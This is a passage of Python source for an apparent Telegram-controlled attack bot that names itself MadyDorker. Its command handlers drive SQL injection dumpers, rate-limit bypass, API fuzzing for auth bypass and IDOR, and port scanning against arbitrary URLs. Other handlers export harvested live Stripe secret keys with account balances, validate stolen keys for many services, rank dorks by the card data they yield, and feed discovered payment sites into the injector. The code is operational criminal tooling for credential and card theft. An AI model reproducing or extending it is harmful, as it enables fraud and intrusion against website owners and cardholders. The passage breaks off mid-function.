    source_lines = []
    for src, count in stats.by_source.items():
        source_lines.append(f"  {src}: {count}")
    source_text = "\n".join(source_lines) if source_lines else "  N/A"

    # Top proxies
    top_lines = []
    for addr, score in stats.top_proxies:
        top_lines.append(f"  {addr} (score: {score:.2f})")
    top_text = "\n".join(top_lines) if top_lines else "  No data yet"

    # Worst proxies
    worst_lines = []
    for addr, fails in stats.worst_proxies:
        worst_lines.append(f"  {addr} ({fails} fails)")
    worst_text = "\n".join(worst_lines) if worst_lines else "  None"

    # Success rate
    total_reqs = stats.total_successes + stats.total_failures
    success_pct = f"{stats.total_successes / total_reqs:.0%}" if total_reqs else "N/A"

    text = (
        f"🔄 <b>Proxy Pool Status</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Status: ✅ Enabled\n"
        f"Strategy: {p.proxy_manager.pool.strategy.value}\n"
        f"Total: {stats.total_proxies}\n"
        f"Alive: {stats.alive_proxies}\n"
        f"Banned: {stats.banned_proxies}\n"
        f"Dead: {stats.dead_proxies}\n\n"
        f"<b>Requests:</b>\n"
        f"  Total: {total_reqs}\n"
        f"  Success: {stats.total_successes}\n"
        f"  Failed: {stats.total_failures}\n"
        f"  Rate: {success_pct}\n"
        f"  Avg latency: {stats.avg_latency_ms:.0f}ms\n\n"
        f"<b>Countries:</b>\n{country_text}\n\n"
        f"<b>Sources:</b>\n{source_text}\n\n"
        f"<b>Top Proxies:</b>\n{top_text}\n\n"
        f"<b>Worst Proxies:</b>\n{worst_text}"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_browser(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /browser command — show headless browser engine stats."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not p.browser_manager:
        pw_status = "✅ Installed" if _HAS_PLAYWRIGHT else "❌ Not installed"
        cfx_status = "✅ Installed" if _HAS_CAMOUFOX else "❌ Not installed"
        await update.message.reply_text(
            f"🌐 <b>Headless Browser Engine</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Status: ❌ Disabled\n"
            f"Camoufox: {cfx_status}\n"
            f"Playwright: {pw_status}\n\n"
            f"Set browser_enabled=True in config.\n"
            f"Install: <code>pip install camoufox</code> or <code>pip install playwright && playwright install chromium</code>",
            parse_mode="HTML",
        )
        return

    stats = p.browser_manager.get_stats()
    engine = stats.get('engine', 'unknown')
    cfx_avail = '✅' if stats.get('camoufox') else '❌'
    bf_avail = '✅' if stats.get('browserforge') else '❌'

    text = (
        f"🌐 <b>Headless Browser Engine</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Status: {'✅ Running' if stats['running'] else '⏳ Idle (starts on demand)'}\n"
        f"Engine: {engine}\n"
        f"Camoufox: {cfx_avail}  BrowserForge: {bf_avail}\n"
        f"Playwright: {'✅ Available' if stats['available'] else '❌ Missing'}\n"
        f"Headless: {p.config.browser_headless}\n"
        f"Max concurrent tabs: {p.config.browser_max_concurrent}\n"
        f"Fallback engines: {', '.join(p.config.browser_engines)}\n\n"
        f"<b>Stats:</b>\n"
        f"  Searches: {stats['searches']}\n"
        f"  Total results: {stats['total_results']}\n"
        f"  Avg results/search: {stats['avg_results']:.1f}\n"
        f"  Errors: {stats['errors']}\n"
        f"  Captchas hit: {stats['captchas_hit']}\n"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_ecom(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /ecom command — show e-commerce checker stats."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.ecom_checker:
        await update.message.reply_text(
            "❌ E-commerce checker is not enabled. Set ecom_checker_enabled=True in config."
        )
        return
    text = p.ecom_checker.get_stats_text()
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_crawlstats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /crawlstats command — show recursive crawler stats."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.crawler:
        await update.message.reply_text(
            "❌ Recursive crawler is not enabled.\n"
            "Set <code>deep_crawl_enabled=True</code> in config.",
            parse_mode="HTML",
        )
        return
    text = p.crawler.get_stats_text()
    text += (
        f"\n\n<b>Config:</b>\n"
        f"  Max depth: {p.config.deep_crawl_max_depth}\n"
        f"  Max pages: {p.config.deep_crawl_max_pages}\n"
        f"  Concurrent: {getattr(p.config, 'deep_crawl_concurrent', 10)}\n"
        f"  Timeout: {p.config.deep_crawl_timeout}s\n"
        f"  Delay: {getattr(p.config, 'deep_crawl_delay', 0.1)}s\n"
        f"  Robots.txt: {getattr(p.config, 'deep_crawl_robots', False)}"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_ports(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /ports command — show port scanner stats."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.port_scanner:
        await update.message.reply_text(
            "❌ Port scanner is not enabled. Set port_scan_enabled=True in config."
        )
        return
    text = p.port_scanner.get_stats_text()
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_oob(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /oob command — show OOB SQLi injector stats."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.oob_injector:
        await update.message.reply_text(
            "❌ OOB SQLi injector is not enabled.\n"
            "Set <code>oob_sqli_enabled=True</code> and configure callback host in config.",
            parse_mode="HTML",
        )
        return
    text = p.oob_injector.get_stats_text()
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_unionstats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /unionstats command — show multi-DBMS union dumper stats."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.union_dumper:
        await update.message.reply_text(
            "❌ Multi-DBMS union dumper is not enabled. Set union_dump_enabled=True in config."
        )
        return
    text = p.union_dumper.get_stats_text()
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_ratelimit(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /ratelimit <url> — test rate limit bypass techniques."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.ratelimit_bypass:
        await update.message.reply_text(
            "❌ Rate limit bypass engine is not available.\n"
            "Install dependencies and set <code>ratelimit_bypass_enabled=True</code>.",
            parse_mode="HTML",
        )
        return

    args = context.args
    if not args:
        await update.message.reply_text(
            "Usage: /ratelimit <code>&lt;url&gt;</code>\n"
            "Tests IP spoofing, header mutation, URL normalization, method swapping.",
            parse_mode="HTML",
        )
        return

    url = args[0].strip()
    if not url.startswith("http"):
        url = "https://" + url

    await update.message.reply_text(f"🚀 Testing rate limit bypasses on:\n<code>{url[:80]}</code>", parse_mode="HTML")

    try:
        report = await p.ratelimit_bypass.test_bypass(url, methods=["GET", "POST"])
        text = p.ratelimit_bypass.format_for_telegram(report)
        await update.message.reply_text(text, parse_mode="HTML")
    except Exception as exc:
        logger.error(f"Rate limit bypass error: {exc}")
        await update.message.reply_text(f"❌ Error: {str(exc)[:200]}")


async def cmd_apifuzz(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /apifuzz <url> — full API endpoint fuzzing."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.api_fuzzer:
        await update.message.reply_text(
            "❌ API fuzzer is not available.\n"
            "Install dependencies and set <code>api_fuzzer_enabled=True</code>.",
            parse_mode="HTML",
        )
        return

    args = context.args
    if not args:
        await update.message.reply_text(
            "Usage: /apifuzz <code>&lt;url&gt;</code>\n"
            "Discovers endpoints, tests auth bypass, IDOR, parameter fuzzing, content-type confusion.",
            parse_mode="HTML",
        )
        return

    url = args[0].strip()
    if not url.startswith("http"):
        url = "https://" + url

    await update.message.reply_text(
        f"🔍 Starting API fuzz on:\n<code>{url[:80]}</code>\n"
        "This may take a few minutes...",
        parse_mode="HTML",
    )

    try:
        report = await p.api_fuzzer.full_fuzz(url)
        text = p.api_fuzzer.format_for_telegram(report)
        # Split if too long
        if len(text) > 4000:
            for i in range(0, len(text), 4000):
                await update.message.reply_text(text[i:i + 4000], parse_mode="HTML")
        else:
            await update.message.reply_text(text, parse_mode="HTML")
    except Exception as exc:
        logger.error(f"API fuzz error: {exc}")
        await update.message.reply_text(f"❌ Error: {str(exc)[:200]}")


# ═══════════════════════ WEBAPP PANEL ═══════════════════════

# cmd_panel is defined and registered in pipeline/reporting.py
# (removed duplicate here to prevent namespace confusion)


async def cmd_keys(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /keys command — export all Stripe keys as .txt file attachment."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.key_validator:
        await update.message.reply_text("❌ API key validator is not enabled.")
        return

    # Get stats text as header
    stats_text = p.key_validator.get_stats_text()

    # Get all stripe keys from DB
    keys = p.db.get_stripe_keys(limit=500, live_only=False)
    live_keys = p.db.get_stripe_keys(limit=500, live_only=True)

    if not keys:
        await update.message.reply_text(
            f"{stats_text}\n\n📭 No Stripe keys in database yet.",
            parse_mode="HTML",
        )
        return

    # Build .txt file content
    lines = []
    lines.append("=" * 60)
    lines.append("  MadyDorker — Stripe Keys Export")
    lines.append(f"  Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    lines.append(f"  Total Keys: {len(keys)} | Live: {len(live_keys)}")
    lines.append("=" * 60)
    lines.append("")

    for i, k in enumerate(keys, 1):
        lines.append(f"--- Key #{i} ---")
        lines.append(f"Domain:    {k.get('domain', 'N/A')}")
        lines.append(f"SK Live:   {k.get('sk_live', 'N/A')}")
        lines.append(f"PK Live:   {k.get('pk_live', 'N/A') or 'N/A'}")
        lines.append(f"Live:      {'YES' if k.get('is_live') else 'NO'}")
        if k.get("is_live"):
            lines.append(f"Account:   {k.get('account_id', '')}")
            lines.append(f"Email:     {k.get('account_email', '')}")
            lines.append(f"Business:  {k.get('business_name', '')}")
            lines.append(f"Country:   {k.get('country', '')}")
            lines.append(f"Balance:   {k.get('balance_json', '{}')}")
            lines.append(f"Charges:   {k.get('charges_count', '?')}")
            lines.append(f"Customers: {k.get('customers_count', '?')}")
            lines.append(f"Products:  {k.get('products_count', '?')}")
            lines.append(f"Subs:      {k.get('subscriptions_count', '?')}")
            lines.append(f"Risk:      {k.get('risk_level', '?')}")
        lines.append(f"Found:     {k.get('found_at', 'N/A')}")
        lines.append(f"URL:       {k.get('url', 'N/A')}")
        lines.append("")

    content = "\n".join(lines)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"stripe_keys_{ts}.txt"
    filepath = os.path.join("exports", filename)
    os.makedirs("exports", exist_ok=True)
    with open(filepath, "w") as f:
        f.write(content)

    # Send summary + file
    await update.message.reply_text(
        f"{stats_text}\n\n"
        f"📦 <b>{len(keys)} keys</b> ({len(live_keys)} live) — sending file...",
        parse_mode="HTML",
    )
    try:
        with open(filepath, "rb") as f:
            await update.message.reply_document(
                document=f,
                filename=filename,
                caption=f"🔑 Stripe Keys Export — {len(keys)} keys ({len(live_keys)} live)",
            )
    except Exception as e:
        await update.message.reply_text(f"❌ Failed to send file: {e}")


async def cmd_mlfilter(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mlfilter command — show ML false positive filter stats."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.ml_filter:
        await update.message.reply_text(
            "❌ ML filter is not enabled. Set ml_filter_enabled=True in config."
        )
        return
    text = p.ml_filter.get_stats_text()
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_hotreload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /hotreload command — reload scanner modules without restarting."""
    if not await require_owner(update): return
    await update.message.reply_text("🔄 Hot-reloading modules...")
    try:
        p = get_pipeline()
        results = p.hot_reload()
        lines = ["<b>🔥 Hot Reload Results:</b>"]
        for mod, status in results.items():
            lines.append(f"  • <code>{mod}</code>: {status}")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
    except Exception as e:
        logger.error(f"Hot reload failed: {e}")
        await update.message.reply_text(f"❌ Hot reload failed: {e}")


async def cmd_skip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /skip command — skip current dork batch or block a domain permanently.

    Usage:
        /skip          — skip current dork batch, move to next cycle
        /skip <domain> — permanently block domain from future scans
    """
    if not await require_owner(update): return
    p = get_pipeline()

    # --- Domain block mode ---
    if context.args:
        domain = context.args[0].strip().lower()
        # Normalise: strip protocol/path, keep bare domain
        if "://" in domain:
            from urllib.parse import urlparse
            domain = urlparse(domain).hostname or domain
        domain = domain.split("/")[0]

        user_id = str(update.effective_user.id) if update.effective_user else "unknown"
        try:
            p.db.block_domain(domain, user_id)
            p._user_blocked_domains.add(domain)
            logger.info("[Skip] User permanently blocked domain: %s", domain)
            await update.message.reply_text(
                f"🚫 <b>Domain blocked</b>: <code>{domain}</code>\n"
                f"Will be skipped in all future scans.\n"
                f"Use /unblock {domain} to reverse.",
                parse_mode="HTML",
            )
        except Exception as exc:
            logger.error("[Skip] Failed to block domain %s: %s", domain, exc)
            await update.message.reply_text(
                f"❌ Failed to block <code>{domain}</code>: {exc}",
                parse_mode="HTML",
            )
        return

    # --- Cycle skip mode (no args) ---
    if not p.running:
        await update.message.reply_text("❌ Pipeline is not running.")
        return
    if p.skip_cycle:
        await update.message.reply_text(
            "⏭ Already skipping — waiting for current URLs to finish..."
        )
        return

    dorks_done = (
        p.reporter.stats.dorks_processed if hasattr(p.reporter, "stats") else "?"
    )
    p.skip_cycle = True
    logger.info("[Skip] User requested cycle skip")
    await update.message.reply_text(
        f"⏭ <b>Skipping current batch</b>\n"
        f"Dorks processed so far: {dorks_done}\n"
        f"Finishing in-flight URLs, then starting next cycle...",
        parse_mode="HTML",
    )


async def cmd_unblock(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /unblock <domain> — remove a domain from the permanent block list."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not context.args:
        # Show currently blocked domains
        blocked = p.db.get_blocked_domains()
        if not blocked:
            await update.message.reply_text("✅ No domains are currently blocked.")
            return
        lines = ["<b>Blocked domains:</b>"]
        for d in blocked[:50]:
            lines.append(f"• <code>{d['domain']}</code>  (by {d.get('blocked_by', '?')})")
        if len(blocked) > 50:
            lines.append(f"\n… and {len(blocked) - 50} more")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
        return

    domain = context.args[0].strip().lower()
    if "://" in domain:
        from urllib.parse import urlparse
        domain = urlparse(domain).hostname or domain
    domain = domain.split("/")[0]

    try:
        p.db.unblock_domain(domain)
        p._user_blocked_domains.discard(domain)
        logger.info("[Unblock] User unblocked domain: %s", domain)
        await update.message.reply_text(
            f"✅ <b>Domain unblocked</b>: <code>{domain}</code>",
            parse_mode="HTML",
        )
    except Exception as exc:
        logger.error("[Unblock] Failed to unblock domain %s: %s", domain, exc)
        await update.message.reply_text(
            f"❌ Failed to unblock <code>{domain}</code>: {exc}",
            parse_mode="HTML",
        )


async def cmd_stores(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stores command — export Shopify stores as .txt file attachment."""
    if not await require_owner(update): return
    p = get_pipeline()
    stores = p.db.get_shopify_stores(limit=500)

    if not stores:
        await update.message.reply_text("📭 No Shopify stores found yet.")
        return

    lines = []
    lines.append("=" * 60)
    lines.append("  MadyDorker — Shopify Stores Export")
    lines.append(f"  Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    lines.append(f"  Total Stores: {len(stores)}")
    lines.append("=" * 60)
    lines.append("")

    for i, s in enumerate(stores, 1):
        lines.append(f"--- Store #{i} ---")
        lines.append(f"Domain:     {s.get('domain', 'N/A')}")
        lines.append(f"URL:        {s.get('url', 'N/A')}")
        lines.append(f"Gateway:    {s.get('payment_gateway', 'N/A')}")
        lines.append(f"Checkout:   {s.get('checkout_url', 'N/A') or 'N/A'}")
        lines.append(f"Has Keys:   {'YES' if s.get('has_stripe_keys') else 'NO'}")
        lines.append(f"Confidence: {s.get('platform_confidence', 0):.0%}")
        lines.append(f"Found:      {s.get('found_at', 'N/A')}")
        lines.append(f"Last Seen:  {s.get('last_seen', 'N/A')}")
        lines.append("")

    content = "\n".join(lines)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"shopify_stores_{ts}.txt"
    filepath = os.path.join("exports", filename)
    os.makedirs("exports", exist_ok=True)
    with open(filepath, "w") as f:
        f.write(content)

    await update.message.reply_text(
        f"🛒 <b>{len(stores)} Shopify stores found</b> — sending file...",
        parse_mode="HTML",
    )
    try:
        with open(filepath, "rb") as f:
            await update.message.reply_document(
                document=f,
                filename=filename,
                caption=f"🛒 Shopify Stores Export — {len(stores)} stores",
            )
    except Exception as e:
        await update.message.reply_text(f"❌ Failed to send file: {e}")


async def cmd_del(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /del command — delete an export file from the server."""
    if not await require_owner(update): return
    import re

    args = context.args
    if not args:
        # List available export files
        export_dir = "exports"
        if not os.path.isdir(export_dir):
            await update.message.reply_text("📁 No exports directory found.")
            return
        files = sorted(os.listdir(export_dir))
        if not files:
            await update.message.reply_text("📁 Export directory is empty.")
            return
        file_list = "\n".join(f"  <code>{f}</code>" for f in files[-20:])
        await update.message.reply_text(
            f"📁 <b>Export Files</b> ({len(files)} total):\n{file_list}\n\n"
            f"Usage: <code>/del filename.txt</code>\n"
            f"Use <code>/del all</code> to delete all exports.",
            parse_mode="HTML",
        )
        return

    target = args[0]

    if target.lower() == "all":
        export_dir = "exports"
        if os.path.isdir(export_dir):
            count = 0
            for f in os.listdir(export_dir):
                try:
                    os.remove(os.path.join(export_dir, f))
                    count += 1
                except Exception as e:
                    logger.debug(f"deleting export files: {e}")
            await update.message.reply_text(f"🗑 Deleted {count} export files.")
        else:
            await update.message.reply_text("📁 No exports directory found.")
        return

    # Validate filename pattern to prevent path traversal
    safe_pattern = re.compile(r"^[\w\-\.]+\.(txt|json|csv)$")
    if not safe_pattern.match(target):
        await update.message.reply_text(
            "❌ Invalid filename. Only .txt/.json/.csv export files allowed."
        )
        return

    filepath = os.path.join("exports", target)
    if not os.path.isfile(filepath):
        await update.message.reply_text(
            f"❌ File not found: <code>{target}</code>", parse_mode="HTML"
        )
        return

    # Delete the file and its sibling formats
    deleted = []
    base = os.path.splitext(target)[0]
    for ext in [".txt", ".json", ".csv"]:
        sibling = os.path.join("exports", base + ext)
        if os.path.isfile(sibling):
            try:
                os.remove(sibling)
                deleted.append(base + ext)
            except Exception as e:
                logger.debug(f"deleting sibling files: {e}")

    if deleted:
        del_list = ", ".join(f"<code>{d}</code>" for d in deleted)
        await update.message.reply_text(f"🗑 Deleted: {del_list}", parse_mode="HTML")
    else:
        await update.message.reply_text("❌ Failed to delete file.")


async def cmd_skvalidate(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /skvalidate command — on-demand validation of a Stripe SK key."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.key_validator:
        await update.message.reply_text("❌ Key validator is not enabled.")
        return

    args = context.args
    if not args:
        await update.message.reply_text(
            "Usage: <code>/skvalidate sk_live_xxxx</code>\n"
            "Validates the key and shows full recon info.",
            parse_mode="HTML",
        )
        return

    key = args[0].strip()
    if not key.startswith("sk_live_") and not key.startswith("sk_test_"):
        await update.message.reply_text(
            "❌ Please provide a valid Stripe secret key (sk_live_* or sk_test_*)."
        )
        return

    await update.message.reply_text(
        f"🔍 Validating <code>{key[:20]}...</code>", parse_mode="HTML"
    )

    try:
        result = await p.key_validator.validate_and_report(
            key_type="stripe_sk",
            key_value=key,
            source_url="manual /skvalidate command",
        )
        if result.is_live:
            acct_lines = "\n".join(
                f"  {k}: {v}" for k, v in result.account_info.items()
            )
            perms = ", ".join(result.permissions) if result.permissions else "unknown"
            await update.message.reply_text(
                f"✅ <b>Key is LIVE!</b>\n"
                f"Key: <code>{result.key_value}</code>\n"
                f"Confidence: {result.confidence:.0%}\n\n"
                f"<b>Account Info:</b>\n<code>{acct_lines}</code>\n\n"
                f"<b>Permissions:</b> {perms}",
                parse_mode="HTML",
            )
        else:
            err = result.error or "Key is dead/invalid"
            await update.message.reply_text(
                f"❌ <b>Key is DEAD</b>\nKey: <code>{key}</code>\nError: {err}",
                parse_mode="HTML",
            )
    except Exception as e:
        await update.message.reply_text(
            f"❌ Validation failed: {e}"
        )


async def cmd_checkkey(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /checkkey command — validate ANY API key (auto-detects type)."""
    if not await require_owner(update): return
    p = get_pipeline()
    if not p.key_validator:
        await update.message.reply_text("❌ Key validator is not enabled.")
        return

    args = context.args
    if not args:
        # Build categorized list of supported types
        validators = sorted(p.key_validator._validators.keys())
        gateway_types = [t for t in validators if any(g in t for g in (
            "stripe", "braintree", "paypal", "square", "razorpay",
            "checkout", "adyen", "flutterwave", "shopify",
        ))]
        cloud_types = [t for t in validators if any(g in t for g in (
            "aws", "openai", "anthropic", "google",
        ))]
        comms_types = [t for t in validators if any(g in t for g in (
            "twilio", "sendgrid", "mailgun", "slack", "telegram", "discord",
        ))]
        dev_types = [t for t in validators if any(g in t for g in (
            "github",
        ))]
        # Anything not categorized
        categorized = set(gateway_types + cloud_types + comms_types + dev_types)
        other_types = [t for t in validators if t not in categorized]

        sections = []
        if gateway_types:
            sections.append(f"💳 <b>Payment Gateways:</b>\n<code>{', '.join(gateway_types)}</code>")
        if cloud_types:
            sections.append(f"☁️ <b>Cloud / AI:</b>\n<code>{', '.join(cloud_types)}</code>")
        if comms_types:
            sections.append(f"📡 <b>Communications:</b>\n<code>{', '.join(comms_types)}</code>")
        if dev_types:
            sections.append(f"🛠 <b>Developer:</b>\n<code>{', '.join(dev_types)}</code>")
        if other_types:
            sections.append(f"🔑 <b>Other:</b>\n<code>{', '.join(other_types)}</code>")

        types_text = "\n\n".join(sections)
        await update.message.reply_text(
            f"🔑 <b>Manual Key Validator</b> ({len(validators)} types)\n\n"
            "<b>Usage:</b>\n"
            "<code>/checkkey &lt;key&gt;</code> — auto-detect type\n"
            "<code>/checkkey &lt;type&gt; &lt;key&gt;</code> — force type\n\n"
            f"{types_text}\n\n"
            "<b>Examples:</b>\n"
            "<code>/checkkey sk_live_abc123...</code>\n"
            "<code>/checkkey rzp_live_abc123...</code>\n"
            "<code>/checkkey production_xxxx_xxxx</code>\n"
            "<code>/checkkey FLWSECK-abc123-X</code>\n"
            "<code>/checkkey pk_sbox_abc123...</code>\n"
            "<code>/checkkey stripe_sk sk_live_abc123...</code>",
            parse_mode="HTML",
        )
        return

    # If 2 args: first is type, second is key
    # If 1 arg: auto-detect type from key value
    # Filter out stray /commands from args
    clean_args = [a for a in args if not a.startswith('/')]
    if not clean_args:
        await update.message.reply_text(
            "❌ No key provided. Usage: <code>/checkkey &lt;key&gt;</code>",
            parse_mode="HTML",
        )
        return

    if len(clean_args) >= 2 and clean_args[0] in p.key_validator._validators:
        key_type = clean_args[0]
        key_value = clean_args[1].strip()
    else:
        # Find the first arg that looks like a key (try all args)
        key_value = None
        key_type = None
        from key_validator import KEY_PATTERNS
        for candidate in clean_args:
            candidate = candidate.strip()
            detected = p.key_validator.detect_keys(candidate)
            if detected:
                key_value = candidate
                key_type = detected[0]["type"]
                break
            for ktype, pattern in KEY_PATTERNS.items():
                if pattern.search(candidate):
                    key_value = candidate
                    key_type = ktype
                    break
            if key_type:
                break

        if not key_value:
            # Last resort: just use the longest arg
            key_value = max(clean_args, key=len).strip()

        if not key_type:
            await update.message.reply_text(
                "❌ Could not auto-detect key type.\n\n"
                "Try: <code>/checkkey &lt;type&gt; &lt;key&gt;</code>\n"
                "Run <code>/checkkey</code> with no args to see supported types.",
                parse_mode="HTML",
            )
            return

    # Check if we have a validator for this type
    if key_type not in p.key_validator._validators:
        await update.message.reply_text(
            f"❌ No validator for type: <code>{key_type}</code>\n"
            f"Key will be stored but cannot be live-checked.",
            parse_mode="HTML",
        )
        return

    await update.message.reply_text(
        f"🔍 Checking <b>{key_type}</b>: <code>{key_value}</code>...",
        parse_mode="HTML",
    )

    try:
        result = await p.key_validator.validate_and_report(
            key_type=key_type,
            key_value=key_value,
            source_url="manual /checkkey command",
        )
        if result.is_live:
            acct_lines = "\n".join(
                f"  <b>{k}:</b> <code>{v}</code>" for k, v in result.account_info.items()
            ) if result.account_info else "  (none)"
            perms = ", ".join(result.permissions) if result.permissions else "n/a"
            risk_emoji = {"critical": "🔴", "high": "🟠", "medium": "🟡", "low": "🟢"}.get(
                result.risk_level, "⚪"
            )
            text = (
                f"✅ <b>KEY IS LIVE!</b> ✅\n\n"
                f"<b>Type:</b> {key_type}\n"
                f"<b>Risk:</b> {risk_emoji} {result.risk_level}\n"
                f"<b>Key:</b> <code>{result.key_value}</code>\n"
                f"<b>Confidence:</b> {result.confidence:.0%}\n\n"
                f"<b>Account Info:</b>\n{acct_lines}\n\n"
                f"<b>Permissions:</b> {perms}"
            )
            await update.message.reply_text(text, parse_mode="HTML")
        else:
            err = result.error or "Key is dead/invalid"
            await update.message.reply_text(
                f"❌ <b>DEAD KEY</b>\n\n"
                f"<b>Type:</b> {key_type}\n"
                f"<b>Key:</b> <code>{key_value}</code>\n"
                f"<b>Reason:</b> {err}",
                parse_mode="HTML",
            )
    except Exception as e:
        await update.message.reply_text(f"❌ Validation error: {e}")


async def cmd_dorkmode(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /dorkmode command — toggle between static, dynamic, or both dork pools."""
    if not await require_owner(update): return
    p = get_pipeline()
    
    modes = {"static": "Static only (hand-crafted operator-rich dorks)",
             "dynamic": "Dynamic only (pattern-generated dorks)",
             "both": "Both static + dynamic (default)"}
    
    if not context.args:
        current = getattr(p.config, 'dork_mode', 'both')
        lines = [f"🎯 <b>Dork Mode:</b> <code>{current}</code>\n"]
        for mode, desc in modes.items():
            marker = " ← current" if mode == current else ""
            lines.append(f"  <code>{mode}</code> — {desc}{marker}")
        lines.append(f"\nUsage: <code>/dorkmode static|dynamic|both</code>")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
        return
    
    mode = context.args[0].lower().strip()
    if mode not in modes:
        await update.message.reply_text(
            f"❌ Invalid mode. Use: <code>static</code>, <code>dynamic</code>, or <code>both</code>",
            parse_mode="HTML")
        return
    
    p.config.dork_mode = mode
    await update.message.reply_text(
        f"✅ Dork mode set to <code>{mode}</code>\n{modes[mode]}",
        parse_mode="HTML")


async def cmd_topdorks(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /topdorks command — show highest-scoring and card-yielding dorks."""
    if not await require_owner(update): return
    p = get_pipeline()

    # Card-yielding dorks (most valuable)
    card_dorks = p.db.get_card_yielding_dorks(limit=10) if hasattr(p, "db") else []
    # Top scoring dorks (weighted composite)
    top_dorks = p.db.get_top_dorks(limit=15) if hasattr(p, "db") else []
    # Aggregate stats
    dork_stats = p.db.get_dork_stats() if hasattr(p, "db") else {}

    lines = ["<b>🏆 Top Dork Performance</b>\n"]

    if dork_stats:
        lines.append(
            f"📊 <b>Totals:</b> {dork_stats.get('total', 0):,} scored | "
            f"{dork_stats.get('total_hits', 0):,} hits | "
            f"{dork_stats.get('total_vulns', 0):,} vulns | "
            f"{dork_stats.get('total_cards', 0):,} cards | "
            f"{dork_stats.get('total_secrets', 0):,} secrets\n"
        )

    if card_dorks:
        lines.append("<b>💳 Card-Yielding Dorks:</b>")
        for i, d in enumerate(card_dorks, 1):
            lines.append(f"  {i}. <code>{d[:80]}</code>")
        lines.append("")

    if top_dorks:
        lines.append("<b>⭐ Top Scored Dorks:</b>")
        for i, (d, score) in enumerate(top_dorks, 1):
            lines.append(f"  {i}. <code>{d[:70]}</code>  ({score:.1f})")
    elif not card_dorks:
        lines.append("No scored dorks yet — let the bot run a few cycles.")

    text = "\n".join(lines)
    if len(text) > 4000:
        parts = [text[i : i + 4000] for i in range(0, len(text), 4000)]
        for part in parts:
            await update.message.reply_text(part, parse_mode="HTML")
    else:
        await update.message.reply_text(text, parse_mode="HTML")


# ==================== PAYMENT DISCOVERY COMMANDS ====================

# Global task handle for background payment discovery
_pay_discover_task: Optional[asyncio.Task] = None


async def cmd_paydiscover(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /paydiscover command — discover payment-processing sites and feed into scanner."""
    if not await require_owner(update): return
    global _pay_discover_task
    
    if not HAS_PAYMENT_DISCOVERY:
        await update.message.reply_text("❌ payment_discovery module not available.")
        return
    
    p = get_pipeline()
    
    if _pay_discover_task and not _pay_discover_task.done():
        await update.message.reply_text("⚠️ Payment discovery already running! Use /paystop to cancel.")
        return
    
    # Parse args: /paydiscover [methods] [gateways]
    # e.g. /paydiscover dorks,ct,backlinks stripe,paypal
    # e.g. /paydiscover all  (runs all 6 methods)
    methods = ["dorks", "ct", "tech"]
    gateways = None
    
    if context.args:
        if len(context.args) >= 1:
            if context.args[0].lower() == "all":
                methods = ["dorks", "ct", "tech", "verify", "backlinks", "directories"]
            else:
                methods = [m.strip() for m in context.args[0].split(",")]
        if len(context.args) >= 2:
            gateways = [g.strip() for g in context.args[1].split(",")]
    
    # Create fresh discoverer with DB persistence
    p.payment_discoverer = PaymentDiscovery(
        gateways=gateways,
        proxy_manager=p.proxy_manager,
        searcher=p.searcher,
        db=p.db,
        max_concurrent=20,
    )
    
    chat_id = update.effective_chat.id
    
    async def _report(msg: str):
        try:
            await context.bot.send_message(chat_id=chat_id, text=msg, parse_mode="HTML")
        except Exception as e:
            logger.debug(f"sending Telegram report: {e}")
    
    async def _run_discovery():
        try:
            results = await p.payment_discoverer.run_full_discovery(
                methods=methods,
                report_callback=_report,
            )
            
            if not results:
                await _report("😕 No payment sites discovered.")
                return
            
            # Feed discovered URLs into the pipeline for scanning
            urls = p.payment_discoverer.get_all_urls()
            injectable = p.payment_discoverer.get_injectable_urls()
            
            await _report(
